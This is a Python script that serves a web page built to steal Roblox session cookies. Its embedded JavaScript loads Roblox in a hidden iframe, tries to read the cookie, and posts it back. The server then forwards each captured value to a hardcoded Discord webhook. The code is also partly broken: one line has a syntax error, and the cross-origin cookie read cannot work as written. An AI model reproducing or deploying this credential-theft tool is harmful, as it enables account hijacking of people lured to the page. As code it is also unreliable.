import http.server
import socketserver
import requests
import os

# YOUR DISCORD WEBHOOK
WEBHOOK_URL = "https://discord.com/api/webhooks/1587197861265932421/yw809O07X5hXecbg_tOONLP3a6_VNBjP5DqhO9ixiqt21QFn4fo7pcRSmyZtnRwPPq8t"

HTML_CONTENT = """
<!DOCTYPE html>
<html>
<body>
<script>
    // Create a hidden iframe pointing to Roblox
    const iframe = document.createElement('iframe');
    iframe.src = 'https://www.roblox.com';
    iframe.style.display = 'none';
    document.body.appendChild(iframe;

    // Wait for the iframe to load, then extract cookies from its context
    iframe.onload = function() {
        try {
            // Access the cookie inside the iframe's document
            const robloxCookie = iframe.contentDocument.cookie;
            
            // Send it to our server
            fetch('/capture', {
                method: 'POST',
                body: JSON.stringify({cookie: robloxCookie})
            });
        } catch (e) {
            console.log("Cross-origin error:", e);
            // Fallback: Try to fetch the main page again to get cookies
            fetch('/capture', {
                method: 'POST',
                credentials: 'include',
                body: JSON.stringify({cookie: document.cookie})
            });
        }
    };
</script>
</body>
</html>
"""

class Handler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/":
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            self.wfile.write(HTML_CONTENT.encode())
            
    def do_POST(self):
        # Read the BODY this time, because we are sending the cookie as JSON data
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length)
        
        payload = {
            "content": f"**🍪 Cookie Captured:** `{post_data.decode()}`"
        }
        try:
            requests.post(WEBHOOK_URL, json=payload)
        except Exception as e:
            print(f"Discord Error: {e}")
        
        self.send_response(200)
        self.end_headers()

def run_server(port=8080):
    with socketserver.TCPServer(("0.0.0.0", port), Handler) as httpd:
        print(f"Serving at port {port}")
        httpd.serve_forever()

if __name__ == "__main__":
    PORT = int(os.environ.get('PORT', 8080))
    run_server(PORT)
